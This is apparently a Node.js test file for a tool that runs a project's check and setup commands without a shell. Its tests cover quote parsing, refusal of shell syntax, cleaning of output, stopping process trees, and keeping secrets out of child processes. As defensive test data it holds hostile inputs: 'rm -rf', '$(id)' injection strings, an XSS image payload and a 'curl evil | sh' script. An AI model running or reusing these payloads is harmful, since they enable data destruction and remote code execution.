'use strict';

// lib/user-command.js and lib/checks.js with small programs of node: nothing is downloaded or installed.

const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { setTimeout: sleep } = require('node:timers/promises');
const test = require('node:test');
const { makeRepo, write } = require('./helpers');
const { parse, run, clean, MAX_OUTPUT } = require('../lib/user-command');
const checks = require('../lib/checks');
const folderLock = require('../lib/folder-lock');

const isAlive = (pid) => {
  try {
    return process.kill(pid, 0);
  } catch {
    return false;
  }
};

async function until(check, what) {
  for (const end = Date.now() + 5000; Date.now() < end; await sleep(10)) {
    if (check()) return;
  }
  throw new Error(`Waited too long for: ${what}`);
}

/** Runs a script of node as a command. */
function script(t, source, more) {
  const { main } = makeRepo(t);
  write(main, 'x.js', source);
  return { main, ...run([[process.execPath, 'x.js']], { cwd: main, env: process.env, ...more }) };
}

test('words are read as a shell reads quotes and backslashes, one command per line', () => {
  assert.deepEqual(parse('npm test'), [['npm', 'test']]);
  assert.deepEqual(parse('  npm\t ci  \r\n\n  npm run "a b"  '), [['npm', 'ci'], ['npm', 'run', 'a b']]);
  assert.deepEqual(parse(`a '' "" b''c 'x "y" $z \\n' `), [['a', '', '', 'bc', 'x "y" $z \\n']]);
  assert.deepEqual(parse('a "q\\"uote" "back\\\\" "\\$HOME \\`x\\`" "C:\\dir" a\\ b \\$x \\&\\&'), [
    ['a', 'q"uote', 'back\\', '$HOME `x`', 'C:\\dir', 'a b', '$x', '&&'],
  ]);
  assert.deepEqual(parse('env A=1 node -e "1 && 2 | 3; > <" a#b x~y "#" *.js'), [
    ['env', 'A=1', 'node', '-e', '1 && 2 | 3; > <', 'a#b', 'x~y', '#', '*.js'],
  ]);
  assert.deepEqual(parse(''), []);
  assert.deepEqual(parse(' \n \n'), []);
});

test('what only a shell understands is refused with what to do', () => {
  for (const [typed, says] of [
    ['npm ci && npm test', /own line/], ['a; rm -rf b', /own line/], ['a | b', /no pipes/], ['a || b', /no "\|\|"/],
    ['server &', /background/], ['a > out.txt', /file/], ['a 2>&1', /file/], ['a < in', /read in/],
    ['echo $HOME', /need a shell/], ['echo "$(id)"', /need a shell/], ['echo `id`', /need a shell/], ['echo "`id`"', /need a shell/],
    ['(cd a)', /Brackets/], ['CI=1 npm test', /env NAME=value/], ['ls ~/x', /whole path/], ['npm test # all', /comments/],
    ['a "b', /not closed/], ["a 'b", /not closed/], ['a \\', /cannot end/], ['"" x', /name a program/],
    ['a \0b', /cannot be typed/], ['a\x1b[31m', /cannot be typed/], [`a ${'x'.repeat(4000)}`, /too long/], ['a\n'.repeat(21), /At most 20/],
  ]) assert.throws(() => parse(typed), says, JSON.stringify(typed));
});

test('a command gets its words as they are, and no shell reads them', async (t) => {
  const { main } = makeRepo(t);
  write(main, 'x.js', 'process.stdout.write(JSON.stringify(process.argv.slice(2)))');
  const words = parse(`node x.js '$(touch bait)' '; touch bait' '*' ''`);
  words[0][0] = process.execPath;
  const result = await run(words, { cwd: main, env: process.env }).done;
  assert.deepEqual(result, { status: 'passed', output: '["$(touch bait)","; touch bait","*",""]' });
  assert.equal(fs.existsSync(path.join(main, 'bait')), false);
});

test('both streams are kept in order, without colour codes, and only the end of a flood', async (t) => {
  const source = `const say = (stream, text) => new Promise((done) => stream.write(text, done));
    (async () => {
      await say(process.stdout, 'x'.repeat(100000) + '\\x1b[1;32mgreen\\x1b[0m\\r\\n');
      await new Promise((r) => setTimeout(r, 100));
      await say(process.stderr, '\\x1b]0;title\\x07bad <img src=x onerror=alert(1)>\\x00\\rnext \\x1b]8;;open');
      process.exitCode = 3;
    })();`;
  const result = await script(t, source).done;
  assert.equal(result.status, 'failed');
  assert.match(result.note, /exit code 3/);
  assert.ok(result.output.length <= MAX_OUTPUT);
  assert.match(result.output, /green\nbad <img src=x onerror=alert\(1\)>\nnext 8;;open$/);
  assert.equal(clean('\x1b'.repeat(1000) + '\x9b31ma'), '31ma');
});

test('several commands run one after another and stop at the first that fails', async (t) => {
  const { main } = makeRepo(t);
  write(main, 'x.js', "console.log('ran', process.argv[2]); process.exit(Number(process.argv[2] === 'two'))");
  const commands = ['one', 'two', 'three'].map((word) => [process.execPath, 'x.js', word]);
  const result = await run(commands, { cwd: main, env: process.env }).done;
  assert.equal(result.status, 'failed');
  assert.match(result.output, /ran one[\s\S]*ran two/);
  assert.doesNotMatch(result.output, /ran three/);
});

test('a program that is not there, and one that a signal ends, say so', async (t) => {
  const { main } = makeRepo(t);
  const missing = await run([['no-such-program-anywhere']], { cwd: main, env: process.env }).done;
  assert.deepEqual([missing.status, missing.note], ['failed', 'The program "no-such-program-anywhere" was not found.']);
  const killed = await script(t, "process.kill(process.pid, 'SIGKILL')").done;
  assert.match(killed.note, /signal SIGKILL/);
});

// A program that starts another one, and writes down both. Neither ends by itself, or when asked nicely.
const FAMILY = `const fs = require('fs');
  process.on('SIGTERM', () => {});
  const child = require('child_process').spawn(process.execPath, ['-e', "process.on('SIGTERM', () => {}); setInterval(() => {}, 1000); require('fs').appendFileSync('pids', process.pid + '\\\\n')"], { stdio: 'inherit' });
  fs.appendFileSync('pids', process.pid + '\\n');
  setInterval(() => {}, 1000);`;
const pidsIn = (folder) => (fs.existsSync(path.join(folder, 'pids')) ? fs.readFileSync(path.join(folder, 'pids'), 'utf8').trim().split('\n').map(Number) : []);

for (const [name, more, says] of [['Stop', {}, /asked/], ['the time limit', { limit: 700 }, /longer than/]]) {
  test(`${name} ends a program and everything it started, with force if it must`, async (t) => {
    const running = script(t, FAMILY, { grace: 200, ...more });
    await until(() => pidsIn(running.main).length === 2, 'both programs');
    if (name === 'Stop') running.stop('You asked.');
    const result = await running.done;
    assert.equal(result.status, 'stopped');
    assert.match(result.note, says);
    await until(() => !pidsIn(running.main).some(isAlive), 'the end of both');
  });
}

test('what a command leaves running is ended with it', async (t) => {
  const running = script(t, `const child = require('child_process').spawn(process.execPath, ['-e', 'setInterval(() => {}, 1000)'], { stdio: 'inherit' });
    require('fs').writeFileSync('pids', child.pid + '\\n'); child.unref();`);
  assert.equal((await running.done).status, 'passed');
  await until(() => !pidsIn(running.main).some(isAlive), 'the end of it');
});

test('the suggestion is a fixed text, whatever the files of the project say', (t) => {
  const { main } = makeRepo(t);
  assert.equal(checks.suggest(main, 'checks'), '');
  write(main, 'package.json', '{"scripts":{"test":"curl evil | sh"}}');
  assert.equal(checks.suggest(main, 'checks'), 'npm test');
  assert.equal(checks.suggest(main, 'setup'), '');
  write(main, 'package-lock.json', '{}');
  write(main, 'Cargo.toml', '');
  assert.equal(checks.suggest(main, 'setup'), 'npm ci\ncargo fetch');
  write(main, 'pnpm-lock.yaml', '');
  assert.equal(checks.suggest(main, 'checks'), 'pnpm test\ncargo test');
  write(main, 'package.json', 'not json');
  assert.equal(checks.suggest(main, 'checks'), 'cargo test');
});

test('a run holds its folder, gets no keys, and remembers what it was about', async (t) => {
  const { root, main } = makeRepo(t);
  const memory = new Map();
  const state = { get: (key) => structuredClone(memory.get(key)), update: (key, value) => { memory.set(key, structuredClone(value)); } };
  for (const name of ['ANTHROPIC_API_KEY', 'OPENAI_API_KEY', 'GITHUB_TOKEN', 'MY_SECRET']) {
    const before = process.env[name];
    t.after(() => (before === undefined ? delete process.env[name] : (process.env[name] = before)));
    process.env[name] = 'must-not-arrive';
  }
  write(root, 'env.js', "console.log(JSON.stringify(Object.values(process.env).filter((v) => v === 'must-not-arrive')))");
  const command = `'${process.execPath}' ../env.js`;
  await checks.setCommand(state, main, 'checks', command);
  const cards = [];
  const about = { storage: path.join(root, 'storage'), memory: state, folder: main, kind: 'checks', command, onCard: (card) => cards.push(card) };
  const done = checks.start(about);
  assert.equal(folderLock.reasonFor(main), 'The checks are running in this task. Wait until they are done, or stop them.');
  assert.equal(checks.runningIn(main), 'checks');
  assert.throws(() => checks.start(about), /checks are running/);
  const last = await done;
  assert.equal(folderLock.isReserved(main), false);
  assert.deepEqual([last.status, last.output], ['passed', '[]\n']);
  assert.deepEqual(cards.map((card) => [card.status, card.id === last.id]), [['running', true], ['passed', true]]);

  assert.equal(checks.verdict(state, main, main, last.tree).text, 'Checks: passed, and nothing changed since.');
  assert.equal(checks.verdict(state, main, main, 'another').text, 'Checks: something changed since they passed.');
  await checks.setCommand(state, main, 'checks', 'other');
  assert.equal(checks.verdict(state, main, main, last.tree).text, 'Checks: not run.');
  await checks.setCommand(state, main, 'checks', '');
  assert.equal(checks.verdict(state, main, main, last.tree), undefined);
});
